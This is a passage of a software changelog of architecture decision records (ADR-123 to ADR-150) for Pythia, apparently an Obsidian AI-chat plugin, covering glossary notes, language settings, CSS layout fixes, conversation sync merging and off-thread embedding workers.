*Previously, 2026-09-15 — ADR-150 (one note per term; the glossary folder is the database). Verified, not assumed: Obsidian Bases is a core plugin where **"each row is a file"**, and Dataview inline fields attach to the **page** with no per-heading scope. A theme-filtered deck is a per-term view, so one note per term is the precondition for the feature, not a preference — and ADR-149's visible labels were solving the wrong half, making fields visible to a reader while leaving every term invisible as a row. Terms are now notes with frontmatter (`aliases` is Obsidian's own property; translations are flat `term_xx` keys because properties have no object type; `theme` holds `[[links]]`), the theme note carries an embedded base filtered to itself, and `Conversation.theme === undefined` means *follow the conversation name* rather than a copy of it. Renaming is centralized so the theme moves with `fileManager.renameFile`, which rewrites the links. Writes merge rather than overwrite. `renderEntry`/`upsertGlossaryEntry` deleted. +34 tests (823).*

*Previously, 2026-09-15 — ADR-149 (the glossary note is the interchange format). The question behind "are there standards for glossaries?" was how to *avoid* building a flashcard reviewer: Pythia captures terms, other tools drill them. Only half of this has standards — terminology content does (SKOS, ISO 12620, ISO 704, TBX), flashcard drilling does not. Two findings followed: **a field inside `%% pythia: … %%` does not exist** to any external reader, and the flat alias list could not say whether "counter" was an inflection or a translation — wrong as of ADR-148's six languages. So card-relevant fields (`Forms:`, `Translations:`, `Context:`) became visible markdown with only provenance left in the comment, `aliases` narrowed to same-language forms, `translations` became language-tagged, `context` is new (one verbatim sentence, ISO 12620's attested context), and ISO 704's definition rules went into the prompt. Labels are English in every vault because they are keys, not prose. +16 tests (797).*

*Previously, 2026-09-15 — ADR-148 (one language setting, resolved per conversation). `outputLanguage` reached only the utility prompts, so a user could pin German and still get English chat answers; it now also feeds `buildSystemPrompt`. Six options (Obsidian's language, the conversation's language, German, English, Italian, Spanish), a global default with a per-conversation override, and one resolver — `BaseProvider.languageLabel(conversation?)` — behind every prompt. Two values resolve rather than name: `auto` adds **no instruction at all** (the absence is the feature) and `obsidian` follows Obsidian's UI locale into any of its ~30 languages. The system prompt gets a longer directive than the utility calls, because a chat answer has to hold its language across turns against a user typing in another one. +16 tests (781).*

*Previously, 2026-09-15 — ADR-147 (the panel was inset from its own leaf). Fifth report of dead space below the composer, after four shipped fixes that all changed padding *inside* the panel. The user then reported that the conversation panel leaves a gap **left and right as well** — and `.p-history` is `inset: 0` on `.pythia-view`, so it outlines the panel's true edges. **No padding inside the composer can produce a gap on the left.** The panel was inset on three sides by its own leaf container; only the bottom strip was large enough to notice. Fixed with `.workspace-leaf-content[data-type="pythia"] { padding: 0 }`. Verified in the failing direction first: without the rule the panel and the history overlay are both inset 8px left, 8px right, 34px bottom; with it, flush on all four sides. ADR-146's change is kept, its explanation withdrawn — the "exactly one 34pt home indicator" arithmetic was numerology, because an ordinary bottom padding produces the same 34. **When a fix fails twice, the next move is not a better guess at the same evidence; it is to get different evidence.**

*Previously, 2026-09-15 — ADR-146 (the composer does not reserve a home indicator; reverses ADR-132/134 and hard rule 7). Fourth report of dead space below the composer. Measured from the screenshot (DPR 3): **42 CSS px below the send button where 8 was intended** — 8 plus exactly one 34pt home indicator, so ADR-134's conditional override is not firing on that device. Rather than debug the measurement a third time, the question became what it was buying: a home indicator is only under the composer when Pythia is the bottom-most thing on screen, and Obsidian's own mobile chrome sits between a sidebar leaf and the edge. `env(safe-area-inset-bottom)` is gone from `.p-input-area` (now `padding: var(--s2) var(--s3) var(--s1)`), and `--p-bottom-inset` / `needsBottomSafeArea` are deleted with it. It stays on `.pythia-modal` and the action sheet, which really do touch the screen edge. Verified with 34px substituted for the env() Chromium reports as 0: 4px below the send button and **0px between the input area and the panel's bottom edge**. 42 → 4. The rule: **`env()` describes the device, not the element.** −4 tests (765).*

*Previously, 2026-09-15 — ADR-145 (a hairline grid on rendered tables). Making wide tables scroll (ADR-131/134) and stopping them splitting words (ADR-144) left a readability problem those fixes created: at sidebar width one cell wraps to three lines beside a neighbour that wraps to one, and with no rules between columns the eye loses which line belongs where. A 1px grid in `--background-modifier-border`, `border-collapse: collapse`, and `padding: 3px var(--s2)`. **A full grid rather than row rules**, because the risk here is the other axis from a page-width table — a multi-line cell beside a single-line one is a column-tracking problem, and a table that scrolls sideways needs a vertical rule to show that a column is half off-screen. The header gets a 2px bottom rule in the same token, not a fill, which would read as a card (hard rules 3/4). Verified at 300px against a theme forcing `break-all`: borders render, `Messbarkeit` still occupies one line box, table 407px in a 300px frame and still scrollable — appearance only, every earlier measurement unchanged.*

*Previously, 2026-09-15 — ADR-144 (corrections: Pythia broke its own words, and a label that never existed). Three records stated that Obsidian themes' `word-break: break-all` split `Messbarkeit` into `Messba / rkeit`. Measured with **no theme loaded at all**: inside `.p-ai-body` a narrow cell splits the word across two line boxes, the identical cell outside it does not. The cause was Pythia's own `.p-ai-body { word-break: break-word }` — a deprecated alias for `overflow-wrap: anywhere` — inherited into every table cell it renders. Fixed with `overflow-wrap: break-word`, which keeps long URLs from overflowing while leaving words intact, on every surface including the ones `decorateTables` never wraps. ADR-135's conclusion survives; its reasoning does not — the selector beat an inherited value, not a theme. Separately, ADR-140 justified the 54px label column as "the reference row's existing label width"; that row has no label and never has, in the DOM — only in the spec. Also fixed: a glossary entry now records the model that actually wrote it (lookups run on the provider's fast model, not `defaultAnthropicModel`), and the two standing lint warnings are gone. +3 tests (769), zero lint warnings.*

*Previously, 2026-09-15 — ADR-143 (choosing a conversation happens in the conversation panel). Linking a passage opened a `ConversationSuggestModal`: a second, differently-shaped search over the same list, on the same screen as the one ADR-107 had just called "the single in-view conversation-search surface". `openHistoryView(pick?)` now takes an optional pick descriptor — without it the panel switches conversations as before, with it a tap hands the conversation to the caller — so search, ranking, snippets, date grouping and the keyboard model are the same code because they are the same panel. Three things change while picking, each because the purpose did: the **delete control and long-press menu are hidden** (a trash icon under a thumb that is aiming to select), the **source conversation is excluded**, and the **placeholder is the caller's**, since it is the only signal of the mode. The modal stays for the command-palette entry points, which can run with no view open. A latent bug surfaced: `historyCleanup` was assigned inside the focus `setTimeout`, so for one tick the panel was open and the controller did not know it, and a second open stacked a second overlay. Paid for structurally — the mount fixture moved to `tests/helpers/viewHarness.ts` and the panel describes to `tests/historyPanel.test.ts`, dropping `viewRender.test.ts` from 650 to 331 lines and **removing the last grandfathered test ceiling** from the ADR-097 ratchet. +8 tests (766).*

*Previously, 2026-09-15 — ADR-142 (a link is a fork, stated in the other direction). ADR-130 built merge as fork's inverse and then dressed it as a different thing: dashed rule on the anchor and banner, `git-merge` icon, label `VERKNÜPFT`. A fork and a link are one relationship seen from two ends, so the link anchor and merged-from banner now **are** the fork anchor and banner — grouped into the same CSS rules, not merely styled to match, so there is no second copy to drift. Chromium confirms every compared computed property and the rendered height are identical. Two exceptions, both requested: the **unlink control stays in the meta line** (a link can be removed; a fork cannot be un-forked), and the header uses the **`link` icon** — the meta line's `unlink` stated positively — with the noun **`VERKNÜPFUNG`** rather than the past participle, because the header names what the card *is*, like `ABZWEIGUNG`. The **mark** stays a dashed underline: with the cards unified it is the only place the distinction survives before the reader taps. ADR-138's stroke rule is narrowed — solid accent now means "a conversation", dotted still means "a term". 34 lines of duplicated CSS deleted.*

*Previously, 2026-09-15 — ADR-141 (summaries: a contract the model can count, and a ceiling the display owns). Generated summaries varied in length by model, arrived as bullet lists inside a five-line inline card, and narrated the session — "a summary was generated and inserted at the top of `_inbox/Unbenannt.md` … as requested". The old rule banned the *opening phrases* only, so the narration moved into the body; and the model was not misbehaving, since that conversation's substance genuinely *was* an action. Both summary prompts now share one `SUMMARY_RULES` block (they had been carrying two drifting copies) that bans the act rather than the phrasing — summarize what a produced document **says** — sets a length the model can count (five sentences, under 100 words, not "brief"), and requires plain prose. The token cap was deliberately left alone: a cap low enough to force brevity truncates instead, and on a reasoning model it also pays for hidden reasoning. Because a prompt is a request, and because summaries already on disk will never be regenerated, the fork and merge anchors also clamp to five lines with a fade and a "mehr" control that appears only on real overflow — measured at 7 lines unclamped, exactly 5 clamped. +6 tests (758).*

*Previously, 2026-09-15 — ADR-140 (the template is a reference, not a caption; supersedes ADR-129's placement). ADR-129 put the template name in the assistant turn label, next to the model, clock and token counts — a row of facts about the *generation*, where a note the user wrote does not belong. It moves to the sources row that web search introduced, **first**, because it is the frame the answer was written in rather than one of the passages inside it, and as a **`[[wikilink]]`**, which is not a new affordance: vault citations in that same row already render that way, and both now share one `renderWikilink`. The template gets **no number** — the numbers are citation indices matching the chips in the prose, and nothing cites the template. Rows run **TEMPLATE → VAULT → WEB**, from the user outwards: the template is theirs, the vault notes are their own knowledge they can correct, the web is the outside and the only part that can rot — which is also the order in which to trust it, and it puts the longest, most-wrapping row last. The vault row is no longer relabelled `SOURCES` when no web row is present. Harmony between the rows comes from one component with one axis of difference (numbered + `↗` for the web, `[[…]]` for the vault), plus a new **54px label column** — the reference row's existing width — so three stacked rows start their chips at one x instead of three. Which turns show it is unchanged (`turnTemplateCaption`: first answer, and wherever a template changes), and it is **removed** from the turn label rather than duplicated. +14 tests (752), the first coverage `ui/sourcesRow.ts` has had. Icons in place of the word labels were considered and declined — the three kinds have no distinct glyphs at 11px, the column is read once rather than aimed at, and the words pair it with the REFERENZ row.*

*Previously, 2026-09-15 — ADR-139 (one date format, and icons centred on cap height). Four reported details in the inline anchors' meta row. The glossary's `erklärt von` prefix is gone — fork and merge show a bare model name, and the prefix is the one part the reader already knows. **All UI dates are now `15 Sep 2026`**, locale-independent like `formatClockTime` already was: `toLocaleDateString` renders "15. Sept. 2026" in German and "Sep 15, 2026" in US English, and a 9px mono label drawn in a fixed rhythm cannot have a width that changes under the user — nor be asserted without pinning a locale. `Im Glossar öffnen` takes the shared `Öffnen →` control, its wording kept as the tooltip. And the meta-row icons now centre on **cap height**, not on `vertical-align: middle`, which centres on x-height and left them a measured 1.09px low beside caps and digits; the 0.09em nudge was picked by measuring two candidates across sans, serif and mono faces and holds within 0.11px in all three. +5 tests (743). Build, lint, file-size and tests green.*

*Previously, 2026-09-15 — ADR-138 (the inline anchors are one component; the fork anchor is its spec). The glossary anchor had drifted faint — `--text-faint` rule and icon, faint label, 12px title, a long open label that wrapped the meta row — and read as disabled next to fork and merge. The cause was ADR-136's argument applied to the wrong element: a term **mark** is the quietest of the four because it repeats many times per screen, but an **anchor** never repeats — it is opened one at a time by a deliberate tap. Fork is now the explicit spec for all three (2px accent rule, accent icon, `--text-muted` 600 label, 11.5px title, shared `Öffnen →`), and the only thing that varies is the rule's stroke: **solid fork, dashed merge, dotted term**. The merge label had drifted the same way and is aligned too. The rule worth keeping: quietness belongs to marks, not to anchors. CSS plus one button label; no behaviour change, 738 tests still green.*

*Previously, 2026-09-15 — ADR-137 (glossary terms match their inflections and translations). Exact matching missed most real occurrences: define "Zähler" and the glossary still misses "Zählers" and "Zählern", and a term defined in a German answer is never recognised in the English the same conversation uses. Entries now carry `aliases`, **stored rather than derived** — a stemmer is language-specific, brutal on German compounds, and above all cannot be corrected by hand, which is ADR-136's whole point. The variants come back from the *same* call as the definition (`DEFINITION:` / `VARIANTS:`, parsed like the existing `TITLE:` / `SUMMARY:` contract), because the model holding the passage is the one that knows whether the answer's "counter" is that "Zähler" — and a second call would double the wait. `buildTermMatcher(terms)` is replaced by `buildTermIndex(entries)` returning `{ matcher, canonical }`: with aliases the matched form is no longer the term, so the mark records the canonical term and tapping "Zählern" opens "Zähler". Canonical terms are registered before aliases so note order cannot decide which entry a word opens. Storage rides last in the existing `%% pythia: … %%` marker, so notes written before this change are byte-identical. +15 tests (738). Build, lint, file-size and tests green. Not runtime-verified in Obsidian.*

*Previously, 2026-09-15 — ADR-136 (glossary: look a term up once, understand it everywhere). Terminology in an answer used to force a fork or a follow-up prompt just to ask "what does this mean". Selecting a term and pressing **Define** now resolves it without touching the message list, because the lookup runs as a utility call like `generateSummary` does. Three decisions, all confirmed by the user against alternatives: **the definition lives in a vault note**, not on the conversation, so it survives deletion, is correctable by hand, and is readable by other tools; **the source is the vault first, then the model given the passage**, which is what lets it explain the sense that applies here rather than every possible meaning, and needs no new API key or off-device call; and **every occurrence is marked in every conversation**, which makes the glossary compound — the second time a term appears anywhere it is already explained and costs nothing. That third choice removed a whole data structure: the note is the only source of truth, so nothing about a term is stored on a conversation. New `services/glossary.ts` (pure: parse, upsert, `buildTermMatcher`), `services/GlossaryService.ts` (vault I/O, lookup chain, cache invalidated by our writes and by hand edits), `ui/GlossaryController.ts`, `repaintTerms` in `HighlightPainter`, `defineTerm` through `BaseProvider`/`LLMProvider`/`LLMRouter`, a `glossaryNote` setting, i18n and CSS. Marks are `<pythia-term>` with a **dotted faint underline** — deliberately the quietest of the four mark types, because it is the only one that repeats. Paid for under the ADR-097 ratchet by extracting `ui/citationPainter.ts` out of `sidebar.ts` and `withConversationBacklink` out of a duplication in `SelectionController` (1,891 → 1,877, ceiling lowered; SelectionController back under 600). +33 tests (723). Build, lint, file-size and tests green. Not runtime-verified in Obsidian.*

*Previously, 2026-09-15 — ADR-135 (review of ADR-134 before trusting it, after two failed fixes). Three findings. **One real gap, fixed:** `adjustForKeyboard` ran only on `visualViewport` events, focus, blur and open — but opening, closing or resizing a leaf moves the panel's bottom edge and fires none of those, so `--p-bottom-inset` would go stale the moment the sidebar's layout changed. Now also subscribed to the workspace's `resize` and `layout-change`. The viewport wiring moved into `watchViewport` in `ui/keyboardInset.ts` (all viewport concerns in one module; `sidebar.ts` 1,903 → 1,891, ceiling lowered). **Two verifications that held:** the conditional inset was tested against the real stylesheet with `env(safe-area-inset-bottom)` substituted for the value iOS computes — 24px padding without the override, 8px with it, 24px again when removed — and the resulting gap below the send button, 26px before, independently matches the 25px measured in the user's screenshot, confirming the diagnosis from a second direction. **And the strongest evidence for the table fix, which is empirical rather than theoretical:** `word-break: normal` appears exactly once in the stylesheet, inside `.pythia-view .p-scroll-frame > table th, td`. The user's 2.10.1 screenshot shows long German words unbroken, which is only possible if `decorateTables` really wrapped that table and that selector really beat the theme. `width: max-content` and `max-width: 32ch` were added to those same two selectors, so they apply for the same reason. Also recorded: after the fix ~8px remains below the composer, not zero — that is `--s2`, deliberate. Build, lint, file-size and 694 tests green.*

*Previously, 2026-09-15 — ADR-134 (the two fixes that did not fix anything). Both ADR-131 and ADR-132 shipped in 2.10.1 and neither resolved what was reported. **Tables:** ADR-131 lifted the width cap with `max-width: none`, which is necessary but not sufficient — a table still sizes itself to its containing block, so it kept fitting the panel and paid for it by wrapping one long cell into an 18-line, 399px-tall column. Measured at a 320px panel it did technically overflow, by 31px, which is why the tests passed and the eye saw no change. Fixed by `width: max-content` plus a `max-width: 32ch` cap per cell: 469px wide in a 296px frame, the long cell at 7 lines, the row at 163px. **Bottom space:** ADR-132 blamed `adjustForKeyboard` setting a height, on the strength of a luminance reading taken from a JPEG that showed the strip darker than the panel. Re-measured on a PNG, the strip is pixel-identical to the chat background (26,26,26), so the panel was filling its leaf all along and the space is padding inside it — **25 CSS px**, the `env(safe-area-inset-bottom)` reserve applying where no home indicator exists. That was the original diagnosis, abandoned on bad evidence. The inset is now measured: `needsBottomSafeArea` compares the panel's bottom edge against the layout viewport, and the view sets `--p-bottom-inset: 0px` when something else is below. ADR-132's change is kept — setting a height on an `overflow: hidden` pane is genuinely unsafe — but its claim to have fixed this strip is withdrawn. +4 tests (694). Build, lint, file-size and tests green.*

*Previously, 2026-09-15 — ADR-133 (a background reload could silently roll a conversation back, losing its newest turn). Reported: an assistant answer that had been on screen was gone an hour later, its user prompt still present, forcing the prompt to be re-sent. `watchDataJson` polls data.json every 5s and calls `reloadFromDisk` on any external mtime change, which on an iCloud or Obsidian Sync vault fires constantly. `reloadFromDisk` cancelled the pending debounced write and `loadPluginData` then did `p.conversations = loaded` — a **wholesale replace with no recency check**. The only guard, `shouldRefuseLoad`, refuses a load of zero conversations; it says nothing about a disk copy that is merely older. So any stale rewrite of data.json replaced fresher in-memory state, and the next save made the rollback permanent — exactly "keeps the earlier turns, loses the newest one". Fixed by reconciling instead of replacing: new pure `mergeConversations(memory, disk)` keeps the newer copy of each conversation by `updatedAt`, keeps conversations present on only one side (no tombstones exist, and resurrecting beats destroying), ties go to memory, disk order preserved with memory-only appended last, and a first load is still exactly the disk list. Whatever memory wins is marked dirty and flushed so disk catches up. Two supporting fixes: the own-write timestamp is now stamped after `saveData` resolves as well as before, so a slow mobile write no longer falls outside its own 3s window and gets re-read as external; and the watcher seeds its mtime baseline from the file instead of the clock, so a data.json older than load time no longer masks the next real external write. +10 tests (690). Build, lint, file-size and tests green. Not runtime-verified in Obsidian.*

*Previously, 2026-09-15 — ADR-132 (the panel stops shrinking itself when no keyboard is open). A reported dead strip under the composer measured **67 CSS px** of uncovered leaf, and the giveaway was that it was *darker than the panel background* and that the panel was cut ~1.4 CSS px below the Send button — clipping the input area's own mandated `env(safe-area-inset-bottom)` padding. Only one thing sets a height on the content pane: `adjustForKeyboard`, which shrank it by `containerBottom - (visualViewport.offsetTop + height)` **on every viewport event, keyboard or not**. In a stacked mobile sidebar the panel is not the bottom-most thing on screen, so that difference is Obsidian's own chrome, not an obstruction — and shrinking by it removed height the panel needed, while `.pythia-view { overflow: hidden }` clipped the rest. Two changes: the compensation is now **gated on a real keyboard** (`ui/keyboardInset.ts`, viewport shrink ≥ 120px — a soft keyboard is ≥250px, chrome and the home indicator are tens of px and are already covered by the CSS safe-area padding), and it applies **`padding-bottom` rather than `height`**, which is what the code's own comment always claimed it did: padding lifts the content while the panel keeps filling and painting its whole leaf, so no strip can be uncovered and no safe-area padding can be clipped. Hard rule 7 is untouched. The decision is a pure function with 8 unit tests (681) because the browser state it reasons about cannot be reproduced headlessly. Corrects an earlier diagnosis in this session that blamed double-counted safe-area padding; measurement of the screenshots disproved it. Build, lint, file-size and tests green. Not runtime-verified in Obsidian.*

*Previously, 2026-09-15 — ADR-131 (wide tables scroll instead of being squeezed). A model-generated table in a ~300px sidebar wrapped every cell, and wrapped them **mid-word**: a heading like `Messbarkeit` rendered as `Messba / rkeit`. (This line originally blamed Obsidian themes' `word-break: break-all`; **ADR-144 corrects that** — the cause was Pythia's own `.p-ai-body { word-break: break-word }`.) The scroll frame for this already existed — `decorateCodeBlocks` has wrapped every `table` in `.p-scroll-frame` with `overflow-x: auto` and drag-to-pan for some time — but it never did anything, because a table with automatic layout shrinks to its container rather than overflowing it, so the frame had nothing to scroll. Two CSS rules under `.pythia-view` (ADR-065 scoping) fix it: `max-width: none` lets the table exceed the frame, and cell rules (`overflow-wrap`/`word-break: normal`, `hyphens: none`, `min-width: 8ch`) stop words being split while still allowing wrapping between them. Measured in headless Chromium at 320px against a theme that forces `break-all`: before, table 296px = frame 296px, not scrollable, `Messbarkeit` across 2 line boxes; after, table 346px in a 296px frame, scrollable, 1 line box. Coverage extended from assistant messages to **every** markdown surface (summary cards, fork anchor, merge anchor) via the new `ui/renderMarkdown.ts`. Three extractions came with it, each shared by more than one caller: `ui/tableDecorator.ts` (`decorateTables`), `ui/dragToPan.ts` (`attachDragToPan`, now shared by code, diagrams and tables) and `ui/renderMarkdown.ts` — `sidebar.ts` 1,920 → 1,912, ceiling lowered. +8 tests (673). Build, lint, file-size and tests green. Not runtime-verified in Obsidian.*

*Previously, 2026-09-14 — ADR-130 (Merge: the inverse of Fork — a passage points at an existing conversation and surfaces its summary in place). Fork carries a selected passage OUT of a conversation into a new one; there was no way to point a passage AT a conversation that already exists, so a reader who recognized "this is the thing I worked through in that other conversation" had to leave, find it, read it, and come back. `Merge` joins the selection toolbar next to `Branch` (assistant content only, same single-message + trimmed-selection rules as fork), opens the existing `ConversationSuggestModal` over every OTHER conversation, and on confirmation records a `MergeLink` on the conversation holding the passage, generating the target's summary first if it has none. The passage then paints as `<pythia-merge class="p-merge-link">` (a dashed accent underline — NOT a third highlighter fill, which would be unreadable next to yellow favorites and accent fork origins) and tapping it opens `.p-merge-anchor`, the mirror of the fork anchor: target name, its conversation summary, `N messages · MODEL · date [· outdated]`, one-tap regenerate, unlink, and `Open →`. **Deliberately display-only** — `ContextBuilder` injects nothing, so a merge costs zero tokens per turn (the user's explicit call; a regression test asserts the system prompt is byte-identical with and without merges). New `ui/MergeController.ts` (which also renders a `.pythia-merge-banner` at the top of the conversation a link points at, so the relationship reads from both ends the way a fork's does, derived on read via the pure `incomingMergeLinks`) + `repaintMergeLinks` in `HighlightPainter`; `persistence.normalizeMerges` guards the read path and `evictConversations` now protects merge targets, so the cap can't silently delete a link's other end. Also extracted `ui/longPress.ts` (one 450 ms gesture for the Send menu, the fork anchor and future surfaces — three hand-rolled copies collapsed into one), moved `unwrapCodeFence` into `services/messageUtils.ts` and `applyAccentContrast` into `ui/accentContrast.ts`, which paid for the new wiring under the ADR-097 ratchet: `sidebar.ts` 1,951 → 1,920, ceiling lowered. +35 tests (665). Build, lint, file-size and tests green. Not runtime-verified in Obsidian (no live window here).*

*Previously, 2026-09-12 — ADR-129 (the template belongs to the answer, not the header; turn labels drop the role caption). The template name was a caption pinned under the header title, which said what the *conversation* was but nothing about which answers it produced — and it had to be `position: absolute` to keep out of the header's flex row (ADR-098). It now rides the assistant turn label, stamped per message (`Message.templateId`, recorded at generation time like `Message.model`) and rendered **only on the turn where a template starts applying** — the first answer, and again wherever a second template takes over mid-conversation — so a constant template is stated once instead of on every turn. Legacy messages fall back to `Conversation.templateId` on both sides of the comparison, so an old conversation captions exactly its first answer with no migration. Same change drops the `DU`/`PYTHIA` role captions (superseding that part of ADR-067): the accent bubble vs. the plain body already distinguishes the two, and the caption was the least informative token on a line that also carries model, template, time and tokens. Label rendering moved out of `sidebar.ts` into `ui/turnLabel.ts` (pure `(row, msg, conv)` functions) to pay for the new code under the ADR-097 ratchet — 2,018 → 1,951, ceiling lowered — and to make the caption rules unit-testable without mounting the view (+8 tests, 630). `.pythia-template-label` and the header's `position: relative` are gone; `i18n` keys `turnUser`/`turnAI` removed, `templateLabel` retained as the caption tooltip. Build/lint/filesize/tests green. Not runtime-verified in Obsidian (no live window here).*

*Previously, 2026-09-10 — ADR-128 (fork anchor: always-current summary + visible regenerate). The origin-side fork anchor already read the fork live on open (so it showed the latest STORED summary), but there was no cue when that summary had gone stale relative to the fork's newer messages, and regenerating was hidden behind a 450 ms long-press on "Öffnen". Now `ForkController.buildForkAnchor` computes staleness (fork's last message timestamp > the displayed summary's `updatedAt`; ISO strings sort chronologically) and (1) appends an `outdated`/`veraltet` marker to the meta line + tints the new refresh control with the accent when stale, and (2) adds a VISIBLE one-tap regenerate button (`.p-fork-anchor-refresh`, `rotate-cw`) that regenerates the displayed summary type (conversation by default, so it also creates a first summary) via the existing `generateForkSummary`. The long-press menu is KEPT (it still lets you choose conversation vs favorites). Deliberate choice: opening the preview does NOT auto-fire an LLM call — "latest" means always show the newest stored summary + flag staleness + make refresh one tap, not spend tokens on every glance (auto-regenerate-on-open remains available as a future opt-in). +i18n (`forkRefreshSummary`, `forkSummaryStale`, en/de) + CSS (`.p-fork-anchor-refresh`). Build/lint/tests green. View code (no new unit test — consistent with the fork-anchor DOM being exercised at the fake-provider seam).*

*Previously, 2026-09-10 — ADR-127 (the model popover stays open after a selection). **Context:** picking a model applied it and closed the popover, so anything that follows a model switch — effort, temperature, max tokens, all reached through the popover's own `Gesprächseinstellungen…` footer — cost a reopen. This bites hardest exactly where it should not: switching to a reasoning model is the case that most often needs an effort change. **Decision:** the popover behaves as a panel, not a one-shot menu. A selection applies the model and repaints the list in place; dismissal is an outside click, Escape, the model badge, or the footer. Every row now owns a check element whose visibility the repaint toggles (it used to be created only for the active row), and a confirmed touch selection clears the armed row so the hint does not linger and a later tap re-arms instead of re-applying. The repaint reads the conversation directly: `applyModelChoice` sets provider/model before its first await, so only the store write is deferred. The footer stays the ONLY route into the settings modal — no auto-open after picking a reasoning model, which would take the panel away again and guess at intent. **Consequence:** one extra dismissal tap for the common switch-and-return path, paid to remove a reopen from every switch-then-configure path; accepted by the user explicitly. No layout or state changes elsewhere — the header is not rebuilt by a model change, so the popover and its anchor survive a selection. Not runtime-verified in Obsidian (no live window here); build/lint/619 tests green.*

*Previously, 2026-09-04 — ADR-126 (embedding: start the Worker from a resource-path URL, not a blob — restores off-thread on `capacitor://` builds). ADR-125 diagnosed WHY indexing froze the app: the environment (origin `capacitor://localhost`, on desktop too) blocks `blob:` URLs, so `new Worker(blobUrl)` is refused and embedding falls back to the UI-thread iframe. ADR-125 made that survivable by throttling; ADR-126 fixes the ROOT by getting inference back OFF the UI thread. The plugin now writes the embedding bundle (the same one inlined in `main.js`, via `getEmbeddingBundle()`) to `<pluginDir>/embedding-worker-<version>.mjs` ONCE per version (stale-version files cleaned up best-effort) and starts the Worker from `adapter.getResourcePath(path)` — a same-origin, blob-free URL the WebView allows where `blob:` is blocked. `WorkerEmbeddingProvider` gained an injected `spawnUrl` (defaults to the blob path); `FallbackEmbeddingProvider` now tries **blob Worker → resource-path Worker → iframe**, so on a `capacitor://localhost` document (where the resource path is same-origin) the Worker starts off-thread and the freeze disappears entirely. Fails safe: if the resource-path Worker also can't start (e.g. `getResourcePath` is cross-origin on some desktop builds, or a `worker-src` CSP blocks it), it falls through to ADR-125's throttled UI-thread build — no regression. Cost: a ~1.6 MB worker file in the plugin dir (syncs once per version; duplicates the inlined bundle — a later build step could emit it instead of writing at runtime). Caveats (honest): same-origin/`worker-src` behavior can't be verified headlessly — the wiring + fallback are unit-tested (619), on-device confirmation needed (the console should stop showing the `blob:` "Not allowed to load local resource" refusal, and indexing should no longer freeze the app).).*

*Previously, 2026-09-04 — ADR-125 (vault RAG: throttle the build when embedding runs on the UI thread — supersedes ADR-124). ADR-124 gated on `Platform.isMobile`, but a Desktop console proved the real signal is different: the origin was `capacitor://localhost` and `blob:` URLs were blocked ("Not allowed to load local resource: blob:…") **on desktop too**, so the Web Worker (loaded from a blob URL) was refused and `FallbackEmbeddingProvider` fell back to the same-origin iframe = inference on the renderer UI thread. A 311-note build then froze the app — and `Platform.isMobile` is false there, so ADR-124 did nothing. The correct signal is whether the Worker actually engaged, not the platform. Fix: providers expose `isOffThread()` (`true` only for a live Worker; the iframe returns `false`; `FallbackEmbeddingProvider` reflects the active backend); `VaultRagService.refresh()` awaits `provider.ready()`, reads it, and when NOT off-thread it (1) `hydrateForQuery()`s an already-populated persisted index and serves queries against it WITHOUT rebuilding (a rebuild would re-freeze the app every session — incremental edits keep it fresh via `applyChanges`), and (2) builds a not-yet-built index THROTTLED — `VaultIndexService.sync` gained a `{ yieldEveryNotes, breatherMs }` throttle, set to yield after EVERY note with a 12 ms breather on the UI-thread path so Obsidian stays responsive during the build (slower, one-time; a Notice explains it). Off-thread keeps the coarse default cadence. `applyChanges`/`reindex` are no longer platform-gated (the throttle + hydrate-skip cover the UI-thread case). This unifies mobile and blocked-worker-desktop under one runtime-detected path and removes ADR-124's "build on desktop" assumption (false when the worker is blocked everywhere). +1 test (throttled sync still indexes every note); 619. Build/lint/filesize green. Caveats (honest): the on-device path still can't be validated headlessly — capability detection, throttle cadence and hydrate logic are unit-tested, live confirmation needed. And throttling fixes the RESPONSIVENESS symptom; if a very large UI-thread build still slows partway from WASM-heap growth, a follow-up can recycle the backend every N notes to bound memory (not done here — it needs the off-thread finding first, and a blob-free Worker via a plugin resource path is the better root fix to try).).*

*Previously, 2026-09-04 — ADR-124 (vault RAG: don't build the index on mobile — query-only). Field report: on a 311-note vault, first indexing degraded app performance after ~half the notes. Console proved the cause: the origin is `capacitor://localhost` (Obsidian **mobile**), and `blob:` URLs are blocked ("Not allowed to load local resource: blob:capacitor://…") — so the Web Worker (loaded from a blob URL) is refused and `FallbackEmbeddingProvider` falls back to the same-origin **iframe, which shares the renderer's UI thread**. A full build then runs hundreds of single-threaded WASM inferences (`ort-wasm-simd-threaded.jsep.mjs`) on the main thread, degrading the whole app as the WASM heap grows. There is no off-thread option on Obsidian mobile, so building there inherently blocks the UI. Fix — **on a main-thread-only backend, never embed vault NOTES; only embed the QUERY** (one inference per turn, cheap even on the UI thread): `refresh()` on mobile calls the new `VaultIndexService.hydrateForQuery()` (loads the persisted index and marks it queryable WITHOUT re-embedding), `applyChanges` (incremental) is skipped, and `reindex` is refused — each with a one-time "build it on desktop" Notice. This works because the index `.bin` lives in the plugin dir (`.obsidian/plugins/<id>/`), so a desktop-built index SYNCS to mobile (like `data.json`) and mobile queries against it; if none exists yet, retrieval returns [] gracefully. `VaultRagService` gained an injectable `isMainThreadOnly` seam (defaults to `Platform.isMobile`) for testability. +2 tests (hydrate-only makes a persisted index queryable with zero note embeds; empty store is ready but returns []). 618 total. Build/lint/filesize green. Caveat (unchanged for this class): the on-device mobile path can't be validated headlessly — the gating + hydrate logic are unit-tested, but on-device confirmation is still needed.).*

*Previously, 2026-09-04 — ADR-123 (per-conversation `data.json` store — REJECTED / won't build). The idea: split conversation persistence out of the single `data.json` into one file per conversation and write only the dirty ones, so a save costs O(dirty) not O(all). It was spec'd (a `splitConversationStore` flag + reversible migration) and then **rejected** without implementing. Reasons: (1) **It doesn't solve the problem it looked like it solved.** The user pain nearby is the iCloud/Obsidian-Sync reload — but that reload is a DELIBERATE feature (ADR-010: cross-device sync via polling — a conversation started on Desktop reaches Mobile), not churn. Its frequency is driven by iCloud touching the synced file, not by our write size, and the manifest would still live in `data.json` and still move on every change — so the split changes reload frequency not at all. (2) **It actively endangers that cross-device hand-off.** iCloud/Obsidian Sync propagate files independently and non-atomically; the single `data.json` is one atomic sync unit, so a conversation and its messages always arrive together. Split across a manifest + N body files, the manifest can reach Mobile before the bodies it names (conversation shows empty), and because the watcher polls only `data.json` (ADR-010), a body arriving later — with no manifest change — is never loaded until the next manifest touch. That's a regression on the exact Desktop→Mobile case, mitigable only by also watching the `conversations/` folder + per-entry hashes — new complexity in service of a downside. (3) **It widens the data-loss surface.** iCloud parks individual files cloud-only (empty read / `.icloud` placeholder); with N files, any body can come back missing, and a naive "missing body ⇒ prune" turns an eviction into a permanent delete. The single-file design 